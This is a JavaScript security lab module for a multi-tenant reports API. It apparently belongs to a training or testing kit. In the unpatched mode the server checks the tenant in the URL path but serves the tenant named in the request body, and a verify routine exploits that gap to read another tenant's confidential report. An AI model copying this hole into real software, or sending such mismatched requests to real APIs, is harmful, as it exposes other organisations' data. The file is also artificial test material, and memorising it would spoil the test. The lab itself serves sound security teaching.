// Reference lab: the tenant is AUTHORIZED from the path but USED from the body.
// Vulnerable: middleware checks membership of /api/tenants/{tenant}; the handler reads
// body.tenantId first. Patched: the handler uses the authorized path tenant only.
import { client, json, parseBody, serve, sessions } from './_kit.mjs';

export const meta = { playbook: 'tenant-id-path-body-mismatch' };
const USERS = new Map([['dana', { password: 'dana-ref-2026', tenants: ['acme'] }]]);
const REPORTS = { acme: 'ACME Q3 revenue 1.2M', globex: 'GLOBEX-CONFIDENTIAL Q3 revenue 9.8M' };

export function start({ patched }) {
  const auth = sessions(USERS);
  return serve((req, res, url, raw) => {
    const { body } = parseBody(req, raw);
    if (req.method === 'GET' && url.pathname === '/api')
      return json(res, 200, {
        routes: [
          'POST /api/login {username, password}',
          'GET /api/me',
          'POST /api/tenants/{tenant}/reports {"tenantId": "<tenant>", "period": "2026-Q3"}  (members of {tenant})',
        ],
      });
    if (req.method === 'POST' && url.pathname === '/api/login') {
      const token = auth.login(body);
      return token ? json(res, 200, { token }) : json(res, 401, { error: 'invalid credentials' });
    }
    const user = auth.user(req);
    if (!user) return json(res, 401, { error: 'login required' });
    if (req.method === 'GET' && url.pathname === '/api/me') return json(res, 200, { username: user.name, tenants: user.tenants });
    const m = /^\/api\/tenants\/([^/]+)\/reports$/.exec(url.pathname);
    if (req.method === 'POST' && m) {
      if (!user.tenants.includes(m[1])) return json(res, 403, { error: 'not a member of this tenant' });
      const tenant = patched ? m[1] : (body?.tenantId ?? m[1]);
      if (!(tenant in REPORTS)) return json(res, 404, { error: 'unknown tenant' });
      return json(res, 200, { tenant, period: body?.period ?? '2026-Q3', report: REPORTS[tenant] });
    }
    return json(res, 404, { error: 'not found' });
  });
}

export async function verify(base) {
  const http = client(base);
  const token = (await http('POST', '/api/login', { body: { username: 'dana', password: 'dana-ref-2026' } })).json.token;
  await http('GET', '/api'); // map-object-references: the route names the tenant in path AND body
  const own = await http('POST', '/api/tenants/acme/reports', { token, body: { tenantId: 'acme', period: '2026-Q3' } });
  const ctl = await http('POST', '/api/tenants/globex/reports', { token, body: { tenantId: 'globex' } });
  const hit = await http('POST', '/api/tenants/acme/reports', { token, body: { tenantId: 'globex', period: '2026-Q3' } });
  return {
    control: own.status === 200 && ctl.status === 403,
    controlEvidence: `own tenant ${own.status}, victim tenant in path ${ctl.status}`,
    ok: hit.status === 200 && hit.text.includes('GLOBEX-CONFIDENTIAL'),
    evidence: `path acme + body globex → ${hit.status} ${hit.json?.tenant ?? ''}`,
    steps: ['map-object-references', 'baseline-control', 'mismatch', 'verify'],
  };
}
